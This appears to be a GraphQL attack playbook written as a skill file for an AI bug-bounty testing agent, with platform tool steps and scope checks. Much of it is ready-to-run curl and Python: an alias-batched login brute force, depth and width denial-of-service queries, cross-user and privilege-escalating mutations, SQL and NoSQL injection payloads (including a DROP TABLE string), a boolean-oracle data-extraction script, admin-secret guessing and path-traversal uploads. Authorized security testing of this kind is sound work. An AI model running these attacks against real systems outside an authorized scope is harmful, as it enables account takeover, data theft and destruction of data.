---
name: graphql-attacks
category: vulnerabilities
aliases: ["graphql-attacks"]
description: Deep GraphQL test catalog routed from the graphql skill - schema extraction and inference when introspection is blocked, array and alias batching, field-level authorization through every graph path, relay node enumeration, subscription auth, resolver injection, persisted queries, uploads, federation and stack defaults, with exact curl and python3 tests.
depends_on: []
---

# GraphQL Attacks

One URL, a document the caller writes, and a resolver behind every field. The endpoint cannot tell
the query a product UI would send from the query you wrote, so authorization has to be decided again
inside every resolver on every path. The families below are the ways that decision is skipped, made
against the wrong object, or made once for an operation and trusted for its children.

`graphql` is the decision layer: fingerprint, one of eight branches (B1 introspection, B2 schema
history, B3 batching, B4 field-level authorization, B5 persisted queries, B6 subscriptions, B7
upload, B8 federation), wire shapes A to E, the class-level tree, stop rules and evidence bar. Read
it first, arrive with one branch verdict and one endpoint; this file is the catalog it routes to.

Routing inside the catalog follows the router's ownership table: depth and cost to `graphql-depth`, error channels to `graphql-error-disclosure`, argument sinks to `graphql-resolver-injection`, admin and aggregate fields to `graphql-admin-analytics`, stack defaults to `apollo` and `hasura`, predicate semantics to `authorization-semantics-review`, enumeration to `idor` and `bola-systematic-enumeration`, socket origin to `websocket-security`, upload storage to `insecure-file-uploads`, write races to `race-conditions`, cache keys to `cache-poisoning`. This file keeps the payloads, variants and inference.

## Mechanism table

| Mechanism | The assumption that breaks | Payload family | Test |
| --- | --- | --- | --- |
| Schema secrecy | "Introspection off hides the schema" | `__type`, suggestions, casing, type guessing | G3 |
| Client as inventory | "The UI lists every operation answered" | retired, `Legacy`, `Internal` names | G12 |
| Request equals operation | "The limiter counts the work" | top-level array batch | G4 |
| Limiter unit | "One request is one unit of cost" | alias fan-out of one field | G4 |
| Depth bound | "Depth is the only axis to inflate" | wide `first: N` fan-out | G5 |
| Operation-level auth | "The checking resolver covers every child" | direct, nested, fragment, search paths | G6 |
| Object id as authority | "The caller is the object named" | foreign node id or argument id | G6, G7 |
| `node(id)` lookup | "The type behind a global id is server-chosen" | decode and re-encode across types | G7 |
| Handshake as session | "Socket auth covers every message" | `connection_init` versus per-message | G8 |
| UI as selection set | "Only UI-requested fields resolve" | full selection set from the dump | G6, G9 |
| Directives as hints | "They change nothing outside the response" | directive-wrapped hidden fields | G9 |
| Filter grammar fixed | "The caller keeps the shipped operators" | operator substitution in filter, sort, search | G10 |
| Hash as operation | "A persisted hash pins the document" | register-and-replay hash with variables | G11 |
| Upload map trusted | "The multipart map is server metadata" | `operations` and `map` parts | G11 |
| Gateway as control | "The subgraph inherits the gateway decision" | `_entities` representation probe | G11 |
| Role headers server-set | "The caller cannot choose its role" | `x-hasura-*` header, weak-JWT claims | G13 |
| Internal path unreachable | "Only the public gateway is exposed" | `/internal/`, `/admin/`, host variants | G13 |
| Legacy keeps its check | "The path carries the check written for it" | suffix sweep on one type | G12 |
| Deactivation revokes | "The REST middleware flag covers GraphQL" | replay of a revoked session | G12 |

## G1. Endpoint and transport survey

```bash
H="https://target.example"; T="$H/graphql"
for p in graphql graphiql playground altair api/graphql gql query v1/graphql api/v1/graphql graphql/console; do
  for m in POST GET; do
    code=$(curl -s -o /tmp/g.out -w '%{http_code}' -X "$m" "$H/$p" -H 'Content-Type: application/json' \
      --data-binary '{"query":"{__typename}"}')
    printf '%-5s %-22s %s %s\n' "$m" "$p" "$code" "$(head -c 80 /tmp/g.out | tr -d '\r\n')"
  done
done
curl -s "$H/graphql?query=%7B__typename%7D" -H 'Accept: application/json'
curl -s -X POST "$H/graphql" -H 'Content-Type: application/graphql' --data-binary '{__typename}'
curl -s -X POST "$H/graphql" -H 'Content-Type: application/x-www-form-urlencoded' --data-urlencode 'query={__typename}'
```

Read the body, not the status: GraphQL answers errors with 200. `data.__typename` confirms the
handler; 400 in GraphQL wording means the endpoint exists and policy is unknown; HTML means an IDE
(GraphiQL, Playground, Altair, Apollo Sandbox), which leaks the schema by default; a
`PersistedQueryNotFound` means APQ is on (G11); 405 on GET only means a POST-only handler (G8, G11).
A transport that answers while another denies is itself the finding.

## G2. Schema dump, snapshot and mutation inventory

```bash
cat > /tmp/introspect.graphql <<'EOF'
query IntrospectionQuery { __schema { queryType { name } mutationType { name } subscriptionType { name }
  types { kind name fields(includeDeprecated: true) { name isDeprecated
    args { name defaultValue type { kind name ofType { kind name ofType { kind name } } } }
    type { kind name ofType { kind name ofType { kind name ofType { kind name } } } } }
    inputFields { name defaultValue type { kind name ofType { kind name } } } interfaces { name }
    enumValues { name } possibleTypes { name } } } }
EOF
python3 -c 'import json;print(json.dumps({"query":open("/tmp/introspect.graphql").read(),"operationName":"IntrospectionQuery"}))' > /tmp/in.json
curl -s -X POST "$T" -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" \
  --data-binary @/tmp/in.json -o /tmp/schema.json
python3 - <<'PY'
import hashlib, json
s = (json.load(open('/tmp/schema.json')).get('data') or {}).get('__schema')
if not s: print('no schema:', open('/tmp/schema.json').read()[:400]); raise SystemExit
types = s['types']
print('types', len(types), 'sha256', hashlib.sha256(json.dumps(types, sort_keys=True).encode()).hexdigest()[:16])
for t in types:
    hits = [f['name'] for f in (t.get('fields') or []) if any(k in f['name'].lower() for k in
        ('private', 'internal', 'admin', 'secret', 'hidden', 'token', 'key', 'hash', 'ssn', 'password', 'audit', 'export'))]
    if hits: print(t['name'], hits)
PY
```

What the dump buys, in value order: protected-naming fields, mutations changing role, ownership,
billing or visibility, arguments taking an object id instead of a scoped handle, interfaces and
unions that let a fragment narrow into an internal type, enums exposing internal states. A dump is
the map, not a finding; resolve a sensitive field before claiming exposure. Keep the hash so two
dumps can be diffed, and record it with `record_fact`.

## G3. Inference when introspection is closed

Blocked `__schema` usually leaves `__type`, `__typename` and the spec-mandated suggestion error open.
The goal is a usable field inventory, not a complete dump.

```bash
post() { curl -s -X POST "$T" -H 'Content-Type: application/json' --data-binary "$1"; echo; }
post '{"query":"{ __type(name: \"Query\") { name fields { name args { name } } } }"}'
post '{"query":"{ __type(name: \"User\") { name fields { name type { name kind } } } }"}'
post '{"query":"{ user { usrname } }"}'
post '{"query":"{ __Schema { types { name } } }"}'
post '{"query":"{ __schema\n{ types { name } } }"}'
post '{"query":"{ \u005f\u005fschema { types { name } } }"}'
```

```python
# /tmp/gql_infer.py: recover names from "Did you mean" errors only.
# usage: python3 gql_infer.py https://target.example/graphql
import json, re, sys, urllib.request
URL, PROBE = sys.argv[1], "zzzz"
def ask(q):
    req = urllib.request.Request(URL, data=json.dumps({"query": q}).encode(),
                                 headers={"Content-Type": "application/json"})
    return json.loads(urllib.request.urlopen(req, timeout=20).read())
def say(r): return " ".join(str(e.get("message", "")) for e in (r.get("errors") or []))
def sugar(t): return re.findall(r"Did you mean .([A-Za-z_][A-Za-z0-9_]*)", t)
roots = sugar(say(ask("{ %s }" % PROBE)))
print("root:", roots)
known = {}
for name in roots[:40]:
    known[name] = sugar(say(ask("{ %s { %s } }" % (name, PROBE))))
    print(name, "->", known[name])
json.dump(known, open("/tmp/gql_inferred.json", "w"), indent=1)
```

Type-name guessing when `__type` answers: `Query`, `Mutation`, `User`, `Admin`, `Account`, `Order`,
`Payment`, `Token`, `Session`, `Config`, `Setting`, `Role`, `Permission`, `InternalNote`, `AuditLog`,
`Flag`, `Secret`, `File`, `ApiKey`, `Webhook`, `Invoice`, `FeatureFlag`, `Export`, each as
`{ __type(name: "User") { name fields { name } } }` in a loop. Tooling for the same job: Clairvoyance
drives suggestions to a schema file, graphw00f fingerprints the server so G13 defaults are known,
InQL exports a schema and generates queries, graphql-cop audits misconfiguration, graphql-voyager
visualizes a dump. All optional; the loop above needs nothing installed.

## G4. Batching, aliasing and limiter units

A top-level JSON array runs N operations in one request; aliases run one operation N times in one
document. Most limiters count requests or operations per IP per minute and miss one of the two. The
finding is the arm that exceeds the documented cap, so compare N single requests, one array batch of
N and one alias document of N.

```bash
python3 - <<'PY'
import json
words = [w.strip() for w in open('/tmp/wordlist.txt') if w.strip()][:100]
json.dump([{"query": 'mutation { login(user: "victim", pass: "%s") { token } }' % w} for w in words[:20]],
          open('/tmp/batch_array.json', 'w'))
json.dump({"query": "{ " + " ".join('a%d: login(user: "victim", pass: "%s") { token }' % (i, w)
          for i, w in enumerate(words)) + " }"}, open('/tmp/batch_alias.json', 'w'))
PY
curl -s -X POST "$T" -H 'Content-Type: application/json' --data-binary @/tmp/batch_array.json | head -c 300
curl -s -X POST "$T" -H 'Content-Type: application/json' --data-binary @/tmp/batch_alias.json | head -c 300
for i in $(seq 1 20); do curl -s -o /dev/null -w '%{http_code} ' -X POST "$T" \
  -H 'Content-Type: application/json' --data-binary '{"query":"{ __typename }"}'; done; echo
```

Alias fan-out also points at mutations: `r0: redeemCoupon(code:"SINGLE-USE") { ok }` repeated N times
in one document is a race primitive (owner: `race-conditions`). Targets worth budget: login,
password reset, OTP and recovery code, invitation acceptance, coupon and gift-card redemption,
referral credits, votes, 2FA disable, email change. For an authentication target the proof needs the
counterexample: N single attempts blocked at request K, one document of N not blocked. CrackQL and
BatchQL automate the alias form.

## G5. Depth, width and amplification

```bash
python3 - <<'PY'
import json, time, urllib.request
URL = "https://target.example/graphql"
def doc(depth):
    sel = "id"
    for _ in range(depth): sel = "friends { %s }" % sel
    return '{ user(id: "1") { %s } }' % sel
for depth in (2, 3, 4, 5, 6, 7):
    req = urllib.request.Request(URL, data=json.dumps({"query": doc(depth)}).encode(),
                                 headers={"Content-Type": "application/json"})
    t0 = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=30); code, size = r.status, len(r.read())
    except Exception as exc:
        code, size = type(exc).__name__, 0
    print("depth", depth, code, size, round(time.time() - t0, 3))
PY
```

About N children per level and D levels materializes roughly N to the D objects; ten children and
six levels is around a million resolver calls from a small document. Measure before claiming: one
warm-up, at least three samples per depth, median of the fast samples, growth curve in the report. A
crash is a robustness bug, not a depth proof; a DoS claim needs repeatable growth or a repeatable
stall and severity has to match the demonstrated effect (corpus `synack-064`).

```bash
curl -s -X POST "$T" -H 'Content-Type: application/json' --data-binary \
'{"query":"{ users(first: 1000) { id email posts(first: 1000) { id title comments(first: 1000) { id } } sessions(first: 1000) { id ip lastActive } } }"}' | head -c 300
```

Width bypasses depth-only limiters because the document stays shallow while the result set grows.
Also try once each: a recursive fragment pair (`fragment A on User { friends { ...B } }` and
`fragment B on User { friends { ...A } }`), sibling aliases of one expensive field, a pagination
sweep with `after` cursors, interface expansion, a custom scalar with an expensive parser. Cost
accounting belongs to `graphql-depth`; this test supplies the documents and the measurement.

## G6. Field-level authorization

The same field is reachable by several graph paths and the check is often attached to one. Query
several paths in one document so every difference is visible in one response.

```bash
cat > /tmp/paths.json <<'EOF'
{"query":"query { direct: user(id: \"FOREIGN\") { id email } viaNode: node(id: \"VXNlcjoy\") { ... on User { id email } } viaPost: post(id: \"OWN-POST\") { author { id email } } viaSearch: users(filter: {role: \"admin\"}) { id email } }"}
EOF
curl -s -X POST "$T" -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW_PRIV" --data-binary @/tmp/paths.json
```

Selection-set expansion: the UI asks six fields, the schema has forty, and a resolver that builds
its projection from the selection set returns all of them.

```bash
python3 - <<'PY' > /tmp/fullsel.json
import json
t = {x['name']: x for x in json.load(open('/tmp/schema.json'))['data']['__schema']['types']}['User']
print(json.dumps({"query": '{ user(id: "OWN") { %s } }' % " ".join(f['name'] for f in t['fields'] if not f['name'].startswith('__'))}))
PY
curl -s -X POST "$T" -H 'Content-Type: application/json' --data-binary @/tmp/fullsel.json | head -c 2000
```

Mutations need their own pass; a write gap is a different finding from a read gap:

```bash
post() { curl -s -X POST "$T" -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW_PRIV" --data-binary "$1"; echo; }
post '{"query":"mutation { updateUser(id: \"FOREIGN\", input: {role: \"ADMIN\"}) { id role } }"}'
post '{"query":"mutation { deleteUser(id: \"FOREIGN\") { success } }"}'
post '{"query":"mutation { setFeatureFlag(name: \"debug\", value: true) { success } }"}'
post '{"query":"mutation { transferOwnership(resourceId: \"FOREIGN\", toUserId: \"SELF\") { ok } }"}'
```

Extra input fields are the mutation-side mass assignment shape: take the input type from the dump,
add every field the UI does not send, keep the foreign target id. A 200 with no visible effect is a
signal, not a failure; it usually means a field check exists there and is worth trying on a sibling.
Verdicts: `data` carrying the foreign value means allow; `data` null with `errors[].path` means parent
passed and the field denied; an authorization code in `errors[].extensions` means the predicate ran;
`Cannot query field` is not a decision. Keep the control pair.

## G7. Relay ids, cursors and object handles

Relay APIs expose `node(id: ID!)` whose argument is usually base64 of `Type:identifier`. Decoding
gives the type and key; re-encoding neighbors and sibling types is the enumeration.

```bash
for gid in $(python3 -c 'import base64;[print(base64.b64encode(("User:%d"%i).encode()).decode()) for i in range(1,6)]'); do
  curl -s -X POST "$T" -H 'Content-Type: application/json' \
    --data-binary "{\"query\":\"{ node(id: \\\"$gid\\\") { __typename ... on User { id email role } } }\"}"; echo
done
```

Other shapes: `gid://product/Order/123`, composite handles like `order-123-456` with a tenant
embedded, v1 UUIDs with Windows byte order (counters in disguise), and `after` cursors that decode to
`arrayconnection:123`, an offset around a page cap. A predictable handle is not by itself a bug; the
finding is the endpoint accepting it without an ownership check. Reconciliation method from the
corpus (`synack-066`): create one object before and one after a known target, decode the counter,
bracket the target in the small band, count but never read other tenants. Swapping the type prefix on
a valid id (`User:1` to `Order:1`) shows whether the type is validated or only parsed.

## G8. Subscriptions and socket authentication

Subscriptions authenticate at the handshake `connection_init`, at cookies on the upgrade, or nowhere
with per-message checks. Test whether a socket authenticated as one principal can subscribe to
another principal's stream, and whether the filter argument is authorized.

```bash
curl -s -i --http1.1 "$H/graphql" -H 'Connection: Upgrade' -H 'Upgrade: websocket' \
  -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' \
  -H 'Sec-WebSocket-Protocol: graphql-transport-ws' -H "Cookie: $COOKIE" | head -20
```

```python
# /tmp/gql_ws.py: subscribe with a foreign filter argument over graphql-transport-ws.
# usage: pip install websockets; python3 gql_ws.py wss://target.example/graphql "session=..." "<doc>"
import asyncio, json, sys, websockets
async def main():
    async with websockets.connect(sys.argv[1], subprotocols=["graphql-transport-ws"],
                                  additional_headers={"Cookie": sys.argv[2]}) as ws:
        await ws.send(json.dumps({"type": "connection_init", "payload": {}}))
        print("init:", await ws.recv())
        await ws.send(json.dumps({"id": "1", "type": "subscribe", "payload": {"query": sys.argv[3]}}))
        while True:
            try: print("frame:", await asyncio.wait_for(ws.recv(), timeout=30))
            except asyncio.TimeoutError: break
asyncio.run(main())
```

Documents in order: notifications for a foreign user id, order or payment updates with no filter,
presence events, admin or system event streams, a filter carrying a foreign tenant id. Then the auth
differential: empty `connection_init` payload, cookie-only upgrade, an `Origin` from an attacker
host. Older servers speak `graphql-ws` with `start` and `data` frames; websockets before 12 takes
`extra_headers`. A cross-origin upgrade streaming the cookie owner's events is a cross-site read
owned by `websocket-security`.

## G9. Fragments, directives and incremental delivery

Fragments narrow types, which becomes an authorization bypass when the type decision is made by the
fragment and the field predicate by the parent. Directives are an execution hint, which makes them a
probe for fields the UI never requests.

```bash
post() { curl -s -X POST "$T" -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW_PRIV" --data-binary "$1"; echo; }
post '{"query":"{ user(id: \"OWN\") { email adminNotes @include(if: true) } }"}'
post '{"query":"{ user(id: \"OWN\") { email adminNotes @skip(if: true) } }"}'
post '{"query":"{ search(query: \"test\") { ... on InternalDocument { content classification } ... on User { email passwordHash } } }"}'
post '{"query":"fragment A on User { friends { ...B } } fragment B on User { friends { ...A } } { user(id: \"OWN\") { ...A } }"}'
post '{"query":"{ user(id: \"OWN\") { id ... @defer { email role } } }"}'
post '{"query":"{ user(id: \"OWN\") @cached { secretField } }"}'
```

`Cannot query field` inside a directive wrapper means absent, not gated; a field answering only under
`@include(if: true)` means the check reads the argument or the selection shape, worth recording even
for your own data. `@defer` changes when a field resolves, not whether it does.

## G10. Arguments reaching the query builder

Search, filter, order and sort are the highest-probability injection points: the server forwards the
caller's string to a database. Which sink to test comes from G2's argument types.

```bash
python3 - <<'PY'
import json, urllib.request
docs = [
 '{ users(filter: "admin\' OR \'1\'=\'1") { id } }',
 '{ users(orderBy: "username; DROP TABLE users--") { id } }',
 '{ users(sort: "id ASC, (SELECT password FROM users LIMIT 1)") { id } }',
 '{ users(filter: {username: "admin", password: {$ne: ""}}) { id } }',
 '{ users(filter: {username: {$regex: "^a"}}) { id } }',
 '{ search(query: "\' WITH 1 AS x MATCH (a) RETURN a; //") { id } }',
]
for d in docs:
    req = urllib.request.Request("https://target.example/graphql",
        data=json.dumps({"query": d}).encode(), headers={"Content-Type": "application/json"})
    try: print(urllib.request.urlopen(req, timeout=20).read()[:200])
    except Exception as exc: print(type(exc).__name__, exc)
PY
```

A boolean oracle turns any of these into extraction when the value cannot be printed but the shape
changes: longer body, different count, different total, status change.

```python
# /tmp/gql_oracle.py: character-at-a-time extraction through a boolean argument.
# usage: python3 gql_oracle.py https://target.example/graphql '<doc with {PAYLOAD}>'
import json, sys, urllib.request
URL, TEMPLATE = sys.argv[1], sys.argv[2]
ALPHABET = "abcdef0123456789{}:-_@."
def ask(payload):
    doc = TEMPLATE.replace("{PAYLOAD}", payload.replace('"', ''))
    req = urllib.request.Request(URL, data=json.dumps({"query": doc}).encode(),
                                 headers={"Content-Type": "application/json"})
    return urllib.request.urlopen(req, timeout=20).read()
baseline, found = len(ask("zzzz")), ""
for _ in range(64):
    for ch in ALPHABET:
        if len(ask("^" + found + ch)) != baseline:
            found += ch; print("prefix:", found); break
    else: break
print("extracted:", found)
```

Replace `^` with the operator the backend supports. Before betting the round: the differential must
repeat, the probe rate must not be rate limited, and the value must belong to another principal; a
count that differs between two of your own objects is a mechanism, not a finding. Sink-level proof
belongs to `graphql-resolver-injection`.

## G11. Persisted queries, uploads and federation

```bash
DOC='{ me { id email role } }'
HASH=$(python3 -c 'import hashlib,sys;print(hashlib.sha256(sys.argv[1].encode()).hexdigest())' "$DOC")
curl -s -X POST "$T" -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW_PRIV" \
  --data-binary "{\"query\":\"$DOC\",\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"$HASH\"}}}"
curl -s -X POST "$T" -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW_PRIV" \
  --data-binary "{\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"$HASH\"}},\"variables\":{\"id\":\"FOREIGN\"}}"
curl -s -D /tmp/p1.h -o /tmp/p1.b -H "Authorization: Bearer $LOW_PRIV" \
  "$T?extensions=%7B%22persistedQuery%22%3A%7B%22version%22%3A1%2C%22sha256Hash%22%3A%22$HASH%22%7D%7D"
curl -s -D /tmp/p2.h -o /tmp/p2.b -H "Authorization: Bearer $HIGH_PRIV" \
  "$T?extensions=%7B%22persistedQuery%22%3A%7B%22version%22%3A1%2C%22sha256Hash%22%3A%22$HASH%22%7D%7D"
grep -iE '^(age|x-cache|vary):' /tmp/p1.h /tmp/p2.h; cmp -s /tmp/p1.b /tmp/p2.b && echo same-body
```

`PersistedQueryNotFound` means APQ is on and the next request registers the document; data with no
document means the hash resolved and is replayable; a different operation means a collision or a
trusted-hash config that does not pin the document; `PersistedQueryNotSupported` means full documents
execute. Identical bodies across two principals plus a growing `Age` means a shared cache.

```bash
printf 'probe 0123456789\n' > /tmp/probe.txt
curl -s -X POST "$T" -H "Authorization: Bearer $LOW_PRIV" \
  -F 'operations={"query":"mutation M($file: Upload!) { upload(file: $file) { id url owner { id } } }","variables":{"file":null}};type=application/json' \
  -F 'map={"0":["variables.file"]};type=application/json' -F '0=@/tmp/probe.txt;type=text/plain'
curl -s -X POST "$T" -H "Authorization: Bearer $LOW_PRIV" \
  --data-binary '{"query":"query($r: [_Any!]!) { _entities(representations: $r) { ... on User { id email role } } }","variables":{"r":[{"__typename":"User","id":"FOREIGN"}]}}'
```

Upload: repeat with `-F '0=@/tmp/probe.txt;filename=../../../../tmp/probe.txt;type=text/plain'` and
`;type=text/html`, then read the URL as a second principal, by direct URL, after a session change.
Ownership, stored path and served content type are the findings; storage checks belong to
`insecure-file-uploads`. Federation: the finding is the pair - the entity allowed through `_entities`
and denied through the public field, or the reverse. Also test whether the subgraph is reachable
directly and trusts an internal identity header the gateway strips.

## G12. Legacy, sibling and deprovisioned operations

```bash
for suffix in "" Legacy V1 V2 Old Internal Admin Batch Bulk Deprecated; do
  curl -s -X POST "$T" -H 'Content-Type: application/json' -H "Authorization: Bearer $LOW_PRIV" \
    --data-binary "{\"query\":\"mutation { publishTheme$suffix(input: {}) { __typename } }\"}" | head -c 140; echo
done
curl -s "$H/static/app.js" -o /tmp/app.js
grep -oE '(query|mutation) [A-Za-z][A-Za-z0-9_]*' /tmp/app.js | sort -u | head -40
grep -oE '"[A-Za-z][A-Za-z0-9_]*(Legacy|Internal|V1|Old)"' /tmp/app.js | sort -u | head -40
```

Sibling sweep: after one gap is confirmed, take the type's full mutation list from the dump and run
the same A/B pair on every one; developers who forget a predicate copy that resolver. The same holds
on the read side: a download query and a details query on the same object often share the check.
Deprovisioned principal: capture a session, have the account deactivated through the product's
setting, then replay reads and writes with the retained token. If GraphQL still answers while REST
denies, the flag lives in middleware or session lookup, not in resolvers. Revoked role: drop a role
you own, keep the token, replay the privileged mutation; a token carrying the role claim keeps the
old authority, one that re-reads it loses it.

## G13. Stack defaults and internal surfaces

| Stack | Default behavior | Bypass |
| --- | --- | --- |
| Hasura | role from JWT claims | `x-hasura-admin-secret` if leaked or default; forged `x-hasura-role` |
| Apollo Server | APQ allowlist, sandbox in non-prod | new hash plus full document fallback |
| Graphene | `DjangoObjectType` exposes model fields | `password_hash`, `is_staff`, `last_login` |
| Hot Chocolate | authorization directives on types | query through an interface without inheritance |
| Absinthe | auth checked at subscribe | token reuse per message, connection hijack |

```bash
curl -s -X POST "$T" -H 'Content-Type: application/json' -H "x-hasura-admin-secret: $CANDIDATE" \
  --data-binary '{"query":"{ __schema { types { name } } }"}' | head -c 300
for p in admin/internal/web/graphql/flow internal/graphql admin/graphql internal/web/graphql; do
  printf '%s ' "$p"
  curl -s -o /tmp/i.out -w '%{http_code}' -X POST "$H/$p" -H 'Content-Type: application/json' \
    -H "Cookie: $COOKIE" --data-binary '{"query":"{__typename}"}'
  echo " $(head -c 80 /tmp/i.out | tr -d '\r\n')"
done
```

Internal endpoints are built for trusted clients and often skip checks the public gateway applies;
the finding is the operation they accept, not their existence.

## Decision tree

Catalog traversal after `graphql` assigned the branch; branch selection stays in the router.

```
Arrive with one endpoint and one branch verdict from graphql.
+- Schema available? full -> G2 index, then branch. partial/blocked -> G3, then branch.
+- B3 limiter: request counted -> array and alias batch (G4); operation counted -> width (G5)
|  before depth; mutations inside one document -> race owner.
+- B4 authorization, four axes: alternate path (G6 nested, fragment, search); alternate object
|  (G7 foreign node id or argument id); alternate operation (G12 legacy, sibling); alternate self
|  (G12 deprovisioned token, revoked role).
+- B5 persisted: registration open (G11), hash with variables (G11), shared cache (G11).
+- B6 socket: handshake-only auth, foreign filter, Origin (G8).
+- B7 upload: ownership, filename, stored path, served type (G11).
+- B8 federation: gateway versus subgraph for one entity (G11).
+- Injection signal -> filter, sort/orderBy, search scalar, JSON operator (G10).
+- Transport mismatch -> GET, form body, content type (G1). Ambiguous status -> channel split (G6).
+- Stack identified -> defaults before product payloads (G13). Nothing yet -> internal (G13).
Stop when the branch decision is recorded; a mapped predicate is not a bug.
```

## Validation

1. Endpoint, transport shape and exact document bytes with variables, replayable from the report.
2. Authorization claims need an A/B pair differing on one axis: same document and principal, own
   object versus foreign object; or same object, two principals.
3. Quote all three channels: status, `errors[].extensions.code` with `errors[].path`, and `data`. A
   200 with `data: null` is a denial, not a success.
4. Schema exposure is validated by resolving a sensitive field, not by listing it.
5. Batching needs the counterexample arm: N singles blocked at the documented limit, one batch or
   alias document of N not blocked, operation count stated.
6. DoS claims need the measured curve: warm-up, three samples per depth, medians, amplification
   factor from returned counts. A crash and one slow request are not proof.
7. Path and federation claims need both layers, and writes need the write read back.
8. State coverage: fields, types or mutations exercised out of the schema total, and untested
   branches.

## False positives

- Introspection open on staging or an internal host; record the host and retest production.
- A visible field whose resolver always returns null or denies; visibility is not access.
- A batch accepted syntactically but executed serially under per-operation limits.
- A relay id that looks sequential but is validated per node.
- A hash accepted while the server ignores `extensions` and needs the full document.
- A socket that authenticates at the handshake and delivers only the caller's own events; a
  `_service` SDL while `_entities` requires a trusted internal header.
- GET accepted for queries but mutations rejected; a cacheable GET the CDN refuses to store; a 403
  from a WAF in front of the resolver (correct behavior).
- A width query returning only the caller's rows; a pagination cap truncating before child resolvers.
- A legacy name that errors before executing; an internal path that answers `__typename` but no
  operation.

## Chain to impact

| Base finding | Chain with | Impact |
| --- | --- | --- |
| Schema dump naming a sensitive field | resolver without an ownership check | mass PII read from a low-privilege session |
| Field authorization gap on PII | alias batching to enumerate ids | bulk PII harvest in single requests |
| IDOR on a billing or invoice resolver | cross-tenant id sweep | platform-wide financial PII |
| Legacy mutation that still resolves | missing check on the legacy path | entitlement or payment bypass |
| Alias batching defeating the limiter | login, OTP or reset brute force | account takeover |
| Mutation outside CSRF middleware | a write landing content on a victim session | stored XSS or victim-readable data |
| Internal endpoint missing checks | workflow or automation mutation | shadow automation under a trusted identity |
| Federation entity bypass | cross-tenant entity materialization | platform-wide record read |

## Evidence bar

A GraphQL finding needs: the endpoint, transport shape and exact document with variables; the schema
or artifact that named the field plus the dump hash; two principals and two objects with ids decoded
where encoded; the A/B transcripts with the one-axis difference visible; the server-side effect read
back in a second request or fresh session; the coverage count and untested branches; and the honest
boundary. Not proof: a dump alone, a field that renders in a browser, a bundle string, an `errors`
message, a null value, an HTTP 200, a scanner report, or a payload that only works against your own
account.

## Platform execution path

1. `chain-building` with `vulnclass="graphql-attacks"` for the class skeleton and proof bar; the
   router `graphql` supplies the branch decision. `family="protocols"` if the name does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the GraphQL host and
   class are in scope and payable; `action="detail"` for the payout table and scope sample.
3. `traffic_search` with `host`, `contains` (`/graphql`, `graphiql`) and `body_contains`
   (`__typename`, `persistedQuery`, `_entities`); `limit` at most 10, `page` for the rest;
   `traffic_get` with `id`; `traffic_blob` with `hash` and `offset` for a truncated dump.
4. `obsidra_test_account`: `action="plan"`, then `action="register"` for the two principals a
   field-level test needs; `list`, `lease`, `release_lease`, `email_check`, `delete`.
5. `browser_session`: `open`, then `navigate` with `lease_id` for an exposed IDE, a SPA that attaches
   headers the proxy never sees, or a subscription UI; `audit_identity`, `checkpoint` before a
   login, `screenshot`, `har` when the flow exists only in the browser.
6. `js_pipeline` with source `traffic` for operation documents, hashes and retired names;
   `recon_run` for the archived build; `insert_assets` with one `endpoint` per GraphQL surface.
7. `record_fact` per branch verdict: `summary`, `detail` (document, schema hash, channel), one line
   of `evidence`, `confidence` `observed` or `inferred`. Record negative verdicts too.
8. `report_finding` with `vulnclass` as the class the branch proved, `name` within 96 characters,
   `severity`, `summary`, `evidence`, `description`, `impact`, `remediation`.
9. `bind_finding_traffic` with `finding_id` and `traffic_refs` roles `baseline` (the denial) and
   `proof` (the allow); then `get_finding_traffic` and `update_finding_report` with the version read.
   `honeypot_check` before trusting a perfect dump on an unfamiliar host; `list_findings` before a
   duplicate family; `prove_goal` only when foreign data was observed.

## Defense-bypass pairs and resolver patterns

| Defense or pattern | Bypass and evidence |
| --- | --- |
| `__schema` blocked | `__type(name:"Query")` still answers, suggestions name fields, alternate casing; Clairvoyance-style inference recovers a usable schema |
| Per-request rate limiting | alias batching counts as one request; CrackQL and BatchQL exist for this unit mismatch |
| CSRF token on POST | mutation accepted over GET or form-encoded POST outside the middleware; disclosed GitLab mutation over GET bypassed CSRF |
| Authorization on the modern operation | the `Legacy` variant still runs old code; disclosed Shopify legacy publish bypassed the purchase entitlement |
| UI hides admin features | call the mutation directly; disclosed Reddit mod-log query answered any authenticated user |
| Query depth limiting | wide queries with `first: 1000` fan-out; width bypasses depth-only limiters |
| Deactivation enforced on REST | flag checked in middleware not resolvers; disclosed GitLab case kept GraphQL read after deactivation |
| Field auth on the parent type | query through a nested relationship; disclosed Shopify field expansion leaked order PII |
| Resolver returns UI-requested fields | add fields from the dump; the same case returned fields the UI never shows |
| Internal endpoint assumed unreachable | `/admin/internal/web/graphql/...` answers from a staff session; disclosed Shopify endpoint lacked checks |
| List predicate missing | query the list with no tenant filter; global rows instead of caller-scoped |

## Corpus basis

| Id | What it establishes here |
| --- | --- |
| `synack-009` | Authorization enforced at a different layer than the caller talks to: UI hid the field, a directory gate covered the index only, an API response was not scoped, a permissions endpoint accepted a role grant from a non-admin.. |
| `synack-036` | An edit endpoint authorized which fields you may edit but not which object; a 200 with no effect proved a field check existed, and a password field from another flow completed takeover.. |
| `synack-049` | A route guard that only checked that a token existed, an SPA trusting a client-supplied `is_active` flag, and a server reading that flag for write authorization.. |
| `synack-066` | An unguessable handle was a counter, and an older sibling endpoint accepted it without an ownership check; bracket, decode, enumerate the band, find the sibling.. |
| `vendor-030` | When knowledge of an unguessable id is the only enforcement, the id is a bearer token; relay ids are that id wrapped in an encoding.. |
| `synack-042` | An invite flow accepted an arbitrary email for an arbitrary account without checking the requester; the role materialized on acceptance, one step before the grant.. |
| `synack-014` | An app-evaluated filter grammar kept its own operator and id; swapping operators and dropping caller constraints returned other users' rows.. |
| `vendor-015` | A sanitizer allowlisted known keys then spread the rest into the query builder, letting an unknown key reach relation traversal; a `startsWith` operator became a character oracle.. |
| `vendor-021` | The rule that enforces auth is not the only path to the backend: alternate listeners, hosts and direct origins reach the same target group.. |
